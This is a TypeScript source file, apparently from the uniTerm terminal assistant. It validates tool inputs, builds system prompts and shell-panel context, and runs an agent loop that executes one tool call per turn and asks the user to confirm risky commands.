    validatedControl = undefined
  } else if (control === 'ctrl_c' || control === 'ctrl_d' || control === 'enter') {
    validatedControl = control
  } else {
    throw new InputValidationError(`control must be one of ctrl_c, ctrl_d, enter`)
  }
  return {
    input: typeof obj.input === 'string' ? obj.input : undefined,
    control: validatedControl,
    send_enter: typeof obj.send_enter === 'boolean' ? obj.send_enter : true,
    panel: typeof obj.panel === 'string' ? obj.panel : undefined,
  }
}

interface AskUserInput {
  question: string
  header?: string
  options: Array<{ label: string; description: string }>
  multiSelect: boolean
}

function validateAskUserInput(raw: unknown): AskUserInput {
  const obj = validateObject(raw, 'ask_user input')
  const rawOptions = obj.options
  const options: Array<{ label: string; description: string }> = []
  if (Array.isArray(rawOptions)) {
    for (const item of rawOptions) {
      if (item && typeof item === 'object' && !Array.isArray(item)) {
        const o = item as Record<string, unknown>
        const label = typeof o.label === 'string' ? o.label : ''
        const description = typeof o.description === 'string' ? o.description : ''
        if (label) options.push({ label, description })
      }
    }
  }
  return {
    question: validateRequiredString(obj.question, 'question'),
    header: typeof obj.header === 'string' ? obj.header : undefined,
    options,
    multiSelect: typeof obj.multiSelect === 'boolean' ? obj.multiSelect : false,
  }
}

interface SaveSkillInput {
  name: string
  description: string
  body: string
}

function validateSaveSkillInput(raw: unknown): SaveSkillInput {
  const obj = validateObject(raw, 'save_skill input')
  return {
    name: validateRequiredString(obj.name, 'name'),
    description: validateRequiredString(obj.description, 'description'),
    body: validateRequiredString(obj.body, 'body'),
  }
}

interface UseSkillInput {
  name: string
}

function validateUseSkillInput(raw: unknown): UseSkillInput {
  const obj = validateObject(raw, 'use_skill input')
  return { name: validateRequiredString(obj.name, 'name') }
}

interface ReadSkillFileInput {
  name: string
  path: string
}

function validateReadSkillFileInput(raw: unknown): ReadSkillFileInput {
  const obj = validateObject(raw, 'read_skill_file input')
  return {
    name: validateRequiredString(obj.name, 'name'),
    path: validateRequiredString(obj.path, 'path'),
  }
}

// F-312: cap the bytes stored in a tool message so a single tool call can't
// blow up the conversation computed. The model can still see the beginning
// and end of long output; the in-between is dropped with a clear marker.
// 32 KB total, 8 KB head, 16 KB tail — biased to the tail because error
// messages and final state almost always live at the bottom of terminal output.
const TOOL_RESULT_MAX_BYTES = 32 * 1024
const TOOL_RESULT_HEAD_BYTES = 8 * 1024
const TOOL_RESULT_TAIL_BYTES = 16 * 1024

export function capToolResult(text: string): string {
  if (text.length <= TOOL_RESULT_MAX_BYTES) return text
  const head = text.slice(0, TOOL_RESULT_HEAD_BYTES)
  const tail = text.slice(text.length - TOOL_RESULT_TAIL_BYTES)
  const omitted = text.length - TOOL_RESULT_HEAD_BYTES - TOOL_RESULT_TAIL_BYTES
  return `${head}\n\n─────── [已截断: 工具结果共 ${text.length} 字节, 已省略 ${omitted} 字节] ────────\n调整工具参数（如 head_lines / tail_lines）或分段调用以查看被截断部分。\n\n${tail}`
}

export function formatExecuteResult(result: ExecuteResult): string {
  if (result.completed ?? (!result.cancelled && !result.timedOut && result.exitCode >= 0)) {
    const code = result.exitCode
    if (code == null || code === -1) return `${result.output}\n\n[COMMAND COMPLETED]\nExit Code: unknown`
    const status = code === 0 ? '[COMMAND COMPLETED]' : '[COMMAND FAILED]'
    return `${result.output}\n\n${status}\nExit Code: ${code}`
  }
  if (!result.timedOut) return `${result.output}\n\n[COMMAND COMPLETION UNCONFIRMED]`
  // Put the timeout guidance right after the status line so the AI sees the
  // verdict before reading the follow-up advice.
  return `${result.output}\n\n[COMMAND TIMED OUT]\n\n`
    + `⚠️ The command did not finish within the timeout and may still be running.\n`
    + `Do not resend the same command.\n`
    + `• If the output shows progress (percentages, scrolling filenames, etc.) → use collect_output to keep waiting\n`
    + `• If the output shows a password/confirmation prompt → use send_terminal_key to respond\n`
    + `• If the command is stuck and unresponsive → use interrupt_command to cancel`
}

// A start rejected because the previous execution still owns the session must
// tell the model how to proceed, not just that it failed — otherwise the model
// can only guess between retrying (futile while busy) and giving up.
function busyOrError(prefix: string, e: any): string {
  const message = String(e?.message ?? e)
  if (message.includes('session is busy')) {
    return '[COMMAND NOT STARTED: session is busy with a previous execution]\n\n'
      + `⚠️ An earlier command may still be running in the terminal.\n`
      + `Do not resend this command yet.\n`
      + `• If the previous command is still producing output → use collect_output to keep waiting for it\n`
      + `• If it is stuck → use interrupt_command to cancel it, then retry`
  }
  return `[${prefix}: ${message}]`
}

function getShellName(path?: string): string {
  if (!path) return 'Unknown'
  const lower = path.toLowerCase()
  if (lower.includes('pwsh')) return 'PowerShell'
  if (lower.includes('powershell')) return 'Windows PowerShell'
  if (lower.includes('bash')) return 'Bash'
  if (lower.includes('zsh')) return 'Zsh'
  if (lower.includes('fish')) return 'Fish'
  if (lower.includes('cmd')) return 'CMD'
  if (lower.includes('sh')) return 'Sh'
  return path.split(/[\\/]/).pop() || 'Unknown'
}

/**
 * Shell-specific suffix: appended to system rules dynamically (NOT cached).
 * Lightweight enough that it doesn't significantly impact cache efficiency.
 */
function getShellGuidance(shellPath?: string, isWindowsShell?: boolean, isWindowsOpenSSH?: boolean): string {
  if (isWindowsOpenSSH) {
    return '\n\nThe first listed panel with an active session is a Windows OpenSSH remote. Its shell could be CMD or PowerShell — determine which first (e.g. run `echo %COMSPEC%` / `ver` for CMD, or `$PSVersionTable` for PowerShell), then use the matching syntax: CMD (dir, type, cd, wmic) or PowerShell (Get-ChildItem, Get-Content, Set-Location).'
  }
  if (isWindowsShell) {
    const isCmd = shellPath?.toLowerCase().includes('cmd')
    return isCmd
      ? '\n\nThe first listed panel with an active session is Windows CMD. Use CMD syntax (dir, cd, type, wmic, etc.).'
      : '\n\nThe first listed panel with an active session is Windows PowerShell. Use cmdlets like Get-ChildItem, Set-Location, Get-Content, etc.'
  }
  return '\n\nThe first listed panel with an active session is a Unix-like shell. Use standard Unix syntax (ls, cat, grep, find, etc.).'
}

/**
 * Whether the given panel is a Windows OpenSSH remote, as detected by the
 * backend from the SSH server identification string and reported via the
 * session:status event. Only meaningful once the connection is established.
 */
function isWindowsOpenSSHPanel(p: { sessionId: string | null } | undefined): boolean {
  if (!p?.sessionId) return false
  return useSessionStore().getRemoteOS(p.sessionId) === 'windows-openssh'
}

/**
 * Build the dynamic context header injected into the latest user message.
 * Carries current shell/terminal state WITHOUT polluting the system prompt.
 */
function buildDynamicContext(sessionId: string): string {
  const store = useAIStore()
  const panelStore = usePanelStore()

  const boundPanels = existingBoundPanelIds(sessionId)
  const panelIds = boundPanels.length > 0
    ? boundPanels
    : (() => {
        const activePanel = getActivePanel()
        return activePanel ? [activePanel.id] : []
      })()

  if (panelIds.length === 0) return ''

  // List every existing bound panel so the model sees the same associated set
  // as the sidebar. Panels without an active session stay visible but marked
  // unavailable instead of disappearing or being silently replaced.
  const panels: NonNullable<ReturnType<typeof panelStore.getPanel>>[] = []
  for (const id of panelIds) {
    const p = panelStore.getPanel(id)
    if (p) panels.push(p)
  }
  if (panels.length === 0) return ''

  const parts: string[] = []
  parts.push('AVAILABLE PANELS:')

  // Collect panels, dedupe titles with id suffix
  const titleCounts = new Map<string, number>()

  // First pass: count titles to detect duplicates
  for (const p of panels) {
    titleCounts.set(p.title, (titleCounts.get(p.title) || 0) + 1)
  }

  // Second pass: build display names
  const multiple = panels.length > 1
  let idx = 1
  for (const p of panels) {
    const shellPath = panelShellPath(p)
    const shellName = shellPath
      ? getShellName(shellPath)
      : (p.type === 'ssh' ? (isWindowsOpenSSHPanel(p) ? 'SSH (Windows OpenSSH)' : 'SSH (Unix-like)') : 'Unknown')

    const displayName = titleCounts.get(p.title)! > 1
      ? `${p.title} (id: ${p.id})`
      : p.title

    const lineParts: string[] = []
    lineParts.push(`  ${idx}. "${displayName}" [${winRMShellLabel(p) || shellName}]`)

    if (p.type === 'ssh' && p.config) {
      lineParts.push(` [SSH: ${p.config.user}@${p.config.host}:${p.config.port}]`)
    }
    if (!p.sessionId) lineParts.push(' (no active session)')

    parts.push(lineParts.join(''))
    idx++
  }

  if (panels.some(p => p && winRMShellLabel(p))) {
    parts.push('For WinRM, use syntax and cmdlets supported by the selected panel’s Windows PowerShell version. Do not assume versions match across panels. On 2.0 avoid newer cmdlets such as Get-CimInstance and ConvertFrom-Json.')
  }

  // Every attached panel is a terminal the model can drive directly via the
  // `panel` tool argument. Require an explicit target instead of relying on an
  // implicit default panel, so the model never assumes a target that differs
  // from what runtime resolution would pick.
  if (multiple) {
    parts.push('\nMultiple terminals are attached. Always pass the target panel\'s exact title as "panel"; a panel marked "(no active session)" cannot be targeted.')
  }

  parts.push('\n' + '='.repeat(40))

  // Associated panel set changed: a previously used panel is no longer bound.
  // There is no single implicit "now targeting" panel — every tool call picks
  // its target explicitly via the `panel` argument — so just point the model
  // back at the refreshed list.
  const lastCtx = store.peekRuntime(sessionId)?.lastPanelContext
  if (lastCtx && boundPanels.length > 0 && !boundPanels.includes(lastCtx.panelId)) {
    parts.push('\n【NOTICE】The set of associated panels changed: a previously used panel is no longer attached. Re-read AVAILABLE PANELS above and pass the target panel\'s exact title as "panel".')
  }

  return parts.join('\n')
}

/**
 * Build the system prompt: static rules from store + lightweight shell guidance.
 * Dynamic context (shell banner, switch notices) goes into the user message.
 */
function buildSystemPrompt(sessionId?: string): string {
  const store = useAIStore()
  const activePanel = getSessionActivePanel(sessionId)
  const shellPath = panelShellPath(activePanel)
  const isWindowsShell = !!shellPath && (
    shellPath.toLowerCase().includes('powershell') ||
    shellPath.toLowerCase().includes('pwsh') ||
    shellPath.toLowerCase().includes('cmd')
  )
  const isWindowsOpenSSH = isWindowsOpenSSHPanel(activePanel)
  return store.systemPrompt + getShellGuidance(shellPath, isWindowsShell, isWindowsOpenSSH) + buildSkillIndex()
}

/**
 * L1 skill index: name + description of enabled skills, appended to the system
 * prompt so the model knows which skills exist (to invoke or avoid duplicating).
 */
function buildSkillIndex(): string {
  const skillStore = useSkillStore()
  const list = skillStore.enabledSkills.filter(s => s.modelInvocable)
  if (list.length === 0) return ''
  const lines = list.map(s => `- /${s.name}: ${s.description}`).join('\n')
  return `\n\nAVAILABLE SKILLS (when one matches the task, call the use_skill tool with its name to load its full instructions before acting; do NOT duplicate an existing one with save_skill):\n${lines}`
}

export async function compactConversation(): Promise<'compacted' | 'noop' | 'failed' | 'busy'> {
  const store = useAIStore()
  const sessionId = store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return 'noop'
  const rt = store.getRuntime(sessionId)
  if (rt.isRunning || rt.pendingCommand || rt.pendingQuestion) return 'busy'
  store.clearFailedRequest(sessionId)
  const revision = rt.contextRevision
  const stoppedAt = rt.stopRevision
  const isCurrent = () => store.hasSession(sessionId) && store.getRuntime(sessionId) === rt
    && rt.contextRevision === revision && rt.stopRevision === stoppedAt
  const prior = store.contextSummaryFor(sessionId)
  store.resetStop(sessionId)
  rt.isRunning = true
  rt.status = 'compacting'
  rt.contextStats = null
  try {
    const configuration = captureChatConfiguration()
    const remoteTools = await loadRemoteMCPTools()
    const result = await prepareAgentContext(buildSystemPrompt(sessionId), [...AVAILABLE_TOOLS, ...remoteTools.map(toAgentToolEntry)],
      false, isCurrent, configuration?.model, true, sessionId)
    return result.failed ? 'failed' : store.contextSummaryFor(sessionId) !== prior ? 'compacted' : 'noop'
  } finally {
    if (rt.status === 'compacting') {
      rt.isRunning = false
      rt.status = 'thinking'
    }
  }
}

/**
 * Run one user turn (plus the autonomous tool loop that follows it).
 *
 * `attachments` are the images / text files the user attached in the sidebar.
 * They are validated by the caller (services/attachments.ts) and forwarded to
 * the model unchanged — uniTerm does not interpret them itself.
 */
export async function runAgent(userInput: string, skillName?: string, skillBody?: string, commandBody?: string, attachments?: AIAttachment[], resume?: {
  configuration: ReturnType<typeof captureChatConfiguration>
  system: string
  messages: Array<Record<string, unknown>>
  remoteTools: Awaited<ReturnType<typeof loadRemoteMCPTools>>
  retry: { count: number; intervalSeconds: number }
  turnCount: number
}, targetSessionId?: string): Promise<RunAgentResult | void> {
  const store = useAIStore()
  const sessionId = targetSessionId ?? store.currentSessionId
  if (!sessionId || !store.hasSession(sessionId)) return
  const rt = store.getRuntime(sessionId)
  const tabStore = useTabStore()
  const panelStore = usePanelStore()

  // Bind the session to the active terminal on its first turn, then acquire
  // every associated terminal atomically. A conflict blocks the send before
  // any message is written; nothing is auto-unbound or retargeted.
  let panelScope = existingBoundPanelIds(sessionId)
  if (panelScope.length === 0) {
    const activePanel = getActivePanel()
    if (activePanel) {
      const owner = tabStore.getAIPanelOwner(activePanel.id)
      if (owner && owner !== sessionId) {
        return { blocked: [{ panelId: activePanel.id, ownerSessionId: owner }] }
      }
      store.replaceBoundPanelIds(sessionId, [activePanel.id])
      panelScope = [activePanel.id]
    }
  }
  if (!hasActiveSessionFor(sessionId)) {
    // No live terminal left for this session: release any lock retained while
    // it waited for confirmation instead of leaking it.
    if (!rt.pendingCommand && !rt.pendingQuestion) {
      rt.isRunning = false
      try { tabStore.releaseAILocks(sessionId) } catch { /* ignore */ }
    }
    return
  }
  const lockResult = tabStore.acquireAILocks(sessionId, panelScope)
  if (!lockResult.ok) {
    if (!rt.pendingCommand && !rt.pendingQuestion) {
      rt.isRunning = false
      try { tabStore.releaseAILocks(sessionId) } catch { /* ignore */ }
    }
    return { blocked: lockResult.conflicts }
  }
  store.clearLockNotice(sessionId)
  store.clearSessionCompleted(sessionId)

  const revision = rt.contextRevision
  const stoppedAt = rt.stopRevision
  const addSessionMessage = (msg: AIMessage): AIMessage => store.addMessage(msg, sessionId)
  store.clearFailedRequest(sessionId)
  // A menu change applies to the next run, never halfway through a tool loop.
  const configuration = resume?.configuration || captureChatConfiguration()
  const preferences = useSettingsStore().settings.ai
  const retry = resume?.retry || { count: normalizeAIRetryCount(preferences.retryCount), intervalSeconds: normalizeAIRetryInterval(preferences.retryIntervalSeconds) }

  // Auto-reject any pending command/question from previous turn
  if (userInput && rt.pendingCommand) {
    addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'tool',
      content: 'User started a new conversation. Previous command was cancelled.',
      tool_call_id: rt.pendingCommand.toolId
    })
    store.clearPendingCommand(sessionId)
  }
  if (userInput && rt.pendingQuestion) {
    addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'tool',
      content: 'User started a new conversation. Previous question was dismissed.',
      tool_call_id: rt.pendingQuestion.toolId
    })
    store.clearPendingQuestion(sessionId)
  }

  // A new user turn opens a fresh provenance window: output observed during
  // the previous turn must not keep gating commands in this one.
  if (userInput || (skillName && skillBody) || commandBody || attachments?.length) {
    resetObservedOutput(sessionId)
  }

  store.resetStop(sessionId)
  rt.isRunning = true
  rt.status = 'thinking'
  rt.contextStats = null
  rt.thinkingText = ''
  rt.thinkingStartedAt = 0

  // Record current panel context so buildDynamicContext can detect terminal switches
  const trackPanelId = panelScope[0] ?? getActivePanel()?.id
  if (trackPanelId) {
    const tp = panelStore.getPanel(trackPanelId)
    store.setLastPanelContext(trackPanelId, panelShellPath(tp) || '', sessionId)
  }

  // An attachment-only turn (paste a screenshot, hit send) is a valid user
  // message with no prose, so attachments count towards "there is something to
  // send" alongside text, skills and commands.
  if (userInput || (skillName && skillBody) || commandBody || attachments?.length) {
    const dynamicCtx = buildDynamicContext(sessionId)
    // skill/command body goes into _contextHeader (sent to model but hidden in UI); content keeps only raw user input
    let header = dynamicCtx || ''
    if (skillName && skillBody) {
      const skillCtx = `[Skill: ${skillName}]\n${skillBody}`
      header = header ? `${skillCtx}\n\n${header}` : skillCtx
      store.addSkillCard(skillName, 'explicit', sessionId)
    }
    if (commandBody) {
      const cmdCtx = `[Command]\n${commandBody}`
      header = header ? `${cmdCtx}\n\n${header}` : cmdCtx
    }
    let content = userInput
    if (!content && skillName) content = `请执行 skill「${skillName}」。`
    else if (!content && commandBody) content = `请执行命令。`
    addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'user',
      content,
      _contextHeader: header || undefined,
      attachments: attachments?.length ? attachments : undefined
    })
  }

  let streamedText = ''
  let requestId = ''
  let activeAssistantMsg: AIMessage | null = null
  let turnThinkingStart = 0
  let unsubToken: (() => void) | null = null
  let unsubThinking: (() => void) | null = null
  let unwatchRun: (() => void) | null = null

  const isCurrent = () => store.hasSession(sessionId) && store.getRuntime(sessionId) === rt
    && rt.contextRevision === revision && rt.stopRevision === stoppedAt

  function finalizeThinkingDuration(msg: AIMessage) {
    if (turnThinkingStart && msg.thinking && !msg.thinkingDurationMs) {
      msg.thinkingDurationMs = Date.now() - turnThinkingStart
    }
    turnThinkingStart = 0
  }
  function cleanupStreamListeners() {
    unsubToken?.()
    unsubToken = null
    unsubThinking?.()
    unsubThinking = null
    unwatchRun?.()
    unwatchRun = null
    if (rt.activeRequestId === requestId) rt.activeRequestId = ''
    rt.retryStatus = null
    activeAssistantMsg = null
  }

  // Each concurrent run registers its own token listener; events are matched
  // by requestId so background sessions stream independently.
  unsubToken = Events.On('ai:token', (ev) => {
    const data: any = ev.data
    if (!isCurrent() || rt.stopRequested || data?.requestId !== requestId) return
    if (activeAssistantMsg && data.text) {
      if (turnThinkingStart && activeAssistantMsg.thinking && !activeAssistantMsg.thinkingDurationMs) {
        finalizeThinkingDuration(activeAssistantMsg)
      }
      activeAssistantMsg.content += data.text
      streamedText += data.text
      rt.retryStatus = null
      rt.status = 'outputting'
    }
  })
  unwatchRun = watch(() => [rt.contextRevision, rt.stopRevision], (next, prev) => {
    if (isCurrent()) return
    if (requestId) CancelAIRequest(requestId).catch(() => {})
    if (store.hasSession(sessionId) && store.getRuntime(sessionId) === rt) {
      store.clearFailedRequest(sessionId)
      if (next[0] !== prev[0]) store.clearInterruptedRetry(sessionId)
      rt.isRunning = false
      rt.retryStatus = null
    }
  }, { flush: 'sync' })

  unsubThinking = Events.On('ai:thinking', (ev) => {
    const data: any = ev.data
    if (!isCurrent() || rt.stopRequested || data?.requestId !== requestId) return
    const text = data.text ?? ''
    if (!text) return
    rt.retryStatus = null
    rt.status = 'thinking'
    if (!turnThinkingStart) {
      turnThinkingStart = Date.now()
      rt.thinkingStartedAt = turnThinkingStart
    }
    rt.thinkingText += text
    if (activeAssistantMsg) {
      activeAssistantMsg.thinking = (activeAssistantMsg.thinking || '') + text
    }
  })

  try {
  // External MCP client tools: fetched once per run and merged into the tool
  // set. A failing/external server degrades to an empty list (see mcpTools).
  const remoteTools = resume?.remoteTools || await loadRemoteMCPTools()
  const mergedTools = [...AVAILABLE_TOOLS, ...remoteTools.map(toAgentToolEntry)]

  let turnCount = resume ? resume.turnCount - 1 : 0
  let compactionFailed = false
  const maxTurns = useSettingsStore().settings.ai.maxTurns ?? 20

  while (maxTurns === 0 || turnCount < maxTurns) {
    if (!isCurrent()) {
      cleanupStreamListeners()
      return
    }
    turnCount++

    if (rt.stopRequested) {
      addSessionMessage({
        id: `msg-${Date.now()}`,
        role: 'tool',
        content: '[INTERRUPTED]'
      })
      rt.isRunning = false
      cleanupStreamListeners()
      return
    }

    // Drain queued user messages at the turn boundary. They were already
    // rendered as user bubbles when submitted (pendingSend); promote them to
    // real turns by applying their stored skill/command headers. Reset
    // turnCount so the new instruction regains its full autonomous-turn budget.
    if (!resume && store.sessionQueuedMessages(sessionId).length > 0) {
      // Each drained message is a real user turn, so it starts a new
      // provenance window just like a fresh runAgent call.
      resetObservedOutput(sessionId)
      store.finalizePendingSend(sessionId)
      turnCount = 0
    }

    const assistantMsg = addSessionMessage({
      id: `msg-${Date.now()}`,
      role: 'assistant',
      content: ''
    })
    activeAssistantMsg = assistantMsg

    const toolUses: Array<{ id: string; name: string; input: Record<string, unknown> }> = []

    requestId = crypto.randomUUID()
    rt.activeRequestId = requestId
    streamedText = ''
    let requestSent = false
    let stopReason = ''
    let failure = { outputObserved: true, retriesExhausted: false }
    const chatOptions: any = {
      configuration,
      requestId,
      sessionId,
      retry,
      system: resume?.system || buildSystemPrompt(sessionId),
      messages: [],
      tools: mergedTools,
      onRetry: (status: { retryNumber: number; maxRetries: number; delaySeconds: number; error?: string }) => {
        if (!isCurrent()) return
        rt.retryStatus = status
        rt.status = 'retrying'
      },
      onRequestError: (status: typeof failure) => { failure = status },
      onStopReason: (reason: string) => { stopReason = reason },
      onChunk: (chunk: string) => {
        if (!isCurrent() || rt.stopRequested) return
        if (streamedText) return // already handled by ai:token events
        assistantMsg.content += chunk
      },
      onToolUse: (tu: { id: string; name: string; input: Record<string, unknown> }) => {
        if (!isCurrent() || rt.stopRequested) return
        toolUses.push(tu)
      }
    }
    try {
      rt.status = 'thinking'
      rt.retryStatus = null
      store.clearInterruptedRetry(sessionId)
      const prepared: Awaited<ReturnType<typeof prepareAgentContext>> = resume ? { messages: resume.messages, failed: false }
        : await prepareAgentContext(chatOptions.system, mergedTools, compactionFailed, isCurrent, configuration?.model, false, sessionId)
      resume = undefined
      compactionFailed ||= prepared.failed
      if (!isCurrent() || rt.stopRequested) throw new ChatCancelledError()
      // Freeze the failed call's input, not a new user turn or previously executed tools.
      chatOptions.messages = JSON.parse(JSON.stringify(prepared.messages))
      requestSent = true
      await chat(chatOptions)
      if (!isCurrent()) { cleanupStreamListeners(); return }
      rt.retryStatus = null
      // Preserve raw API message blocks for conversation history
      if (chatOptions._rawApiMsg) {
        assistantMsg._rawApiMsg = chatOptions._rawApiMsg
      }
      // Record normalized token usage (real or estimated fallback) on both
      // the assistant message and the session cumulative summary.
      const turnUsage = (chatOptions as any)._usage
      if (turnUsage) {
        assistantMsg.usage = turnUsage
        store.recordSessionUsage(sessionId, turnUsage, true)
      }
      // Backfill thinking if live ai:thinking events were missed
      const thinkingFromResponse = (chatOptions as any)._thinkingText as string | undefined
      if (thinkingFromResponse && !assistantMsg.thinking) {
        assistantMsg.thinking = thinkingFromResponse
        if (!rt.thinkingText.includes(thinkingFromResponse)) {
          rt.thinkingText += thinkingFromResponse
        }
      }
      // Stamp duration if the turn ended without visible output tokens
      finalizeThinkingDuration(assistantMsg)
      if (!rt.stopRequested && stopReason === 'max_tokens') {
        throw new Error('Model output was truncated at the token limit. Ask for a shorter response or split the task.')
      }
      if (!rt.stopRequested && stopReason === 'tool_use' && toolUses.length === 0) {
        throw new Error('The model requested a tool but returned no tool call. Check the server tool calling configuration.')
      }
      // Save immediately so the complete assistant content and raw API message are persisted
      store.doSave(sessionId ?? undefined)
    } catch (e: any) {
      if (!isCurrent()) {
        cleanupStreamListeners()
        return
      }
      const errMsg = e.message ?? String(e)
      const partialText = assistantMsg.content
      // Convert the failed assistant placeholder to a display-only tool message.
      // This keeps the error visible in the UI without polluting the API conversation.
      assistantMsg.role = 'tool'
      if (e instanceof ChatCancelledError || rt.stopRequested) {
        assistantMsg.content = '[INTERRUPTED]'
      } else if (e instanceof ChatTimeoutError) {
        assistantMsg.content = '[TIMEOUT]'
      } else {
        assistantMsg.content = `[Error: ${errMsg}]`
      }
      if (partialText) assistantMsg.content = `${partialText}\n\n${assistantMsg.content}`
      delete assistantMsg._rawApiMsg
      delete assistantMsg.tool_calls
      if (requestSent && !(e instanceof ChatCancelledError) && !rt.stopRequested) {
        const snapshot = { configuration, system: chatOptions.system, messages: chatOptions.messages, remoteTools, retry, turnCount }
        const retryRequest = async () => {
          if (rt.failedRequest?.retry !== retryRequest || !isCurrent() || rt.isRunning || rt.pendingCommand || rt.pendingQuestion) return
          await runAgent('', undefined, undefined, undefined, undefined, snapshot, sessionId)
        }
        rt.failedRequest = {
          partialOutput: failure.outputObserved || !!partialText || !!assistantMsg.thinking,
          exhausted: failure.retriesExhausted,
          retry: retryRequest,
        }
      }
      store.setDebugInfo(store.conversationFor(sessionId), errMsg, sessionId)
      // The placeholder was saved before the request. Persist the failure
      // immediately too, otherwise the last failed turn stays blank on disk.
      store.doSave(sessionId ?? undefined)
      rt.isRunning = false
      cleanupStreamListeners()
      return
    }

    if (rt.stopRequested) {
      // Cancel any tool calls that were received but not executed
      const cancelledIds = new Set<string>()
      const rawContent = assistantMsg._rawApiMsg?.content
      if (Array.isArray(rawContent)) {
        for (const block of rawContent) {
          if (block.type === 'tool_use' && !cancelledIds.has(block.id)) {
            addSessionMessage({
              id: `msg-${Date.now()}`,
              role: 'tool',
              content: 'Command was cancelled by user (Stop).',
              tool_call_id: block.id
            })
            cancelledIds.add(block.id)
          }
        }
      }
      // If no tool calls were pending, the user stopped during text generation.
      // Replace the partial assistant message with a clean stop notice.
      if (cancelledIds.size === 0) {
        assistantMsg.role = 'tool'
        assistantMsg.content = '[INTERRUPTED]'
        delete assistantMsg._rawApiMsg
        delete assistantMsg.tool_calls
      }
      rt.isRunning = false
      cleanupStreamListeners()
      return
    }

    // Enforce single tool call.
    //
    // When the model answers with parallel tool calls, only the first one is
    // executed. The dropped ones stay in assistantMsg._rawApiMsg but never
    // receive a tool_result, which leaves a *dangling* tool_use in the stored
    // session. contextGroups() (aiContext.ts) treats an invocation without a
    // result as unresolved and keeps its group open, so it swallows the whole
    // remaining transcript into a single group. compactionCut() cannot trim
    // that group ("the newest meaningful group is always retained"), so the
    // request stays over budget every turn and the oversized tool results in
    // it get stubbed — the conversation effectively loses its history.
    //
    // Record a tool_result for every dropped call so the stored history stays
    // consistent — same shape as the stopRequested path above.
    if (toolUses.length > 1) {
      for (const skipped of toolUses.slice(1)) {
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: '[Skipped: uniTerm executes one tool call per turn.]',
          tool_call_id: skipped.id
        })
      }
      toolUses.splice(1)
    }

    // Store tool calls in the message for UI confirmation
    if (toolUses.length > 0) {
      assistantMsg.tool_calls = toolUses.map(tu => ({
        id: tu.id,
        type: 'function' as const,
        function: {
          name: tu.name,
          arguments: JSON.stringify(tu.input)
        }
      }))
    }

    if (!assistantMsg.content && toolUses.length === 0) {
      assistantMsg.content = '[No response received from the model. Check your API settings and network connection.]'
      rt.isRunning = false
      cleanupStreamListeners()
      return
    }

    if (toolUses.length === 0) {
      // If the user queued messages while the model was responding, don't end —
      // continue looping so the next iteration drains and processes them.
      if (store.sessionQueuedMessages(sessionId).length > 0) {
        continue
      }
      rt.isRunning = false
      if (!rt.stopRequested) store.markSessionCompleted(sessionId)
      cleanupStreamListeners()
      return
    }

    // Process exactly one tool call
    const tu = toolUses[0]

    // Surface a malformed tool_use back to the model instead of executing it.
    // Returns true if the caller should `continue` (skip this iteration).
    function handleInvalidInput(reason: string): true {
      addSessionMessage({
        id: `msg-${Date.now()}`,
        role: 'tool',
        content: `[Error: invalid ${tu.name} input — ${reason}]. Retry with the documented JSON shape.`,
        tool_call_id: tu.id
      })
      return true
    }

    if (tu.name === 'execute_command') {
      let validated: ExecuteCommandInput
      try {
        validated = validateExecuteCommandInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const command = validated.command
      // Honor the model-provided timeout as-is (no clamping); the validator
      // falls back to 60s when the argument is missing or invalid.
      const timeoutMs = validated.timeout_ms
      const headLines = validated.head_lines
      const tailLines = validated.tail_lines
      const risk = await getRisk(tu)
      const echoed = commandEchoesObservedOutput(command, sessionId)

      if (shouldConfirm(risk, echoed)) {
        store.setPendingCommand({
          messageId: assistantMsg.id,
          toolId: tu.id,
          toolName: tu.name,
          command,
          risk,
          dangerous: risk === 'dangerous',
          panel: validated.panel,
          timeout: timeoutMs,
          headLines,
          tailLines
        }, sessionId)
        rt.status = 'confirming'
        assistantMsg.tool_calls = [{
          id: tu.id,
          type: 'function' as const,
          function: {
            name: tu.name,
            arguments: JSON.stringify(tu.input)
          }
        }]
        rt.isRunning = false
        cleanupStreamListeners()
        return
      }

      try {
        rt.status = 'executing'
        const panelTitle = validated.panel
        const result = await executeCommand(command, timeoutMs, headLines, tailLines, () => !isCurrent() || rt.stopRequested, panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        if (result.cancelled || rt.stopRequested) {
          addSessionMessage({
            id: `msg-${Date.now()}`,
            role: 'tool',
            content: '[INTERRUPTED]'
          })
          rt.isRunning = false
          cleanupStreamListeners()
          return
        }
        noteObservedOutput(result.output, command, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(formatExecuteResult(result)),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: busyOrError('Error executing command', e),
          tool_call_id: tu.id
        })
      }
    } else if (tu.name === 'start_command') {
      let validated: StartCommandInput
      try {
        validated = validateStartCommandInput(tu.input)
      } catch (e: any) {
        if (e instanceof InputValidationError) { if (handleInvalidInput(e.message)) continue }
        throw e
      }
      const command = validated.command
      const risk = await getRisk(tu)
      const echoed = commandEchoesObservedOutput(command, sessionId)

      if (shouldConfirm(risk, echoed)) {
        store.setPendingCommand({
          messageId: assistantMsg.id,
          toolId: tu.id,
          toolName: tu.name,
          command,
          risk,
          dangerous: risk === 'dangerous',
          panel: validated.panel
        }, sessionId)
        rt.status = 'confirming'
        assistantMsg.tool_calls = [{
          id: tu.id,
          type: 'function' as const,
          function: {
            name: tu.name,
            arguments: JSON.stringify(tu.input)
          }
        }]
        rt.isRunning = false
        cleanupStreamListeners()
        return
      }

      try {
        rt.status = 'executing'
        const panelTitle = validated.panel
        const result = await startCommand(command, panelTitle, panelScope)
        if (!isCurrent()) { cleanupStreamListeners(); return }
        noteObservedOutput(result.output, command, sessionId)
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: capToolResult(result.output || '(command started)'),
          tool_call_id: tu.id
        })
      } catch (e: any) {
        if (!isCurrent()) { cleanupStreamListeners(); return }
        addSessionMessage({
          id: `msg-${Date.now()}`,
          role: 'tool',
          content: busyOrError('Error starting command', e),
          tool_call_id: tu.id
        })
      }
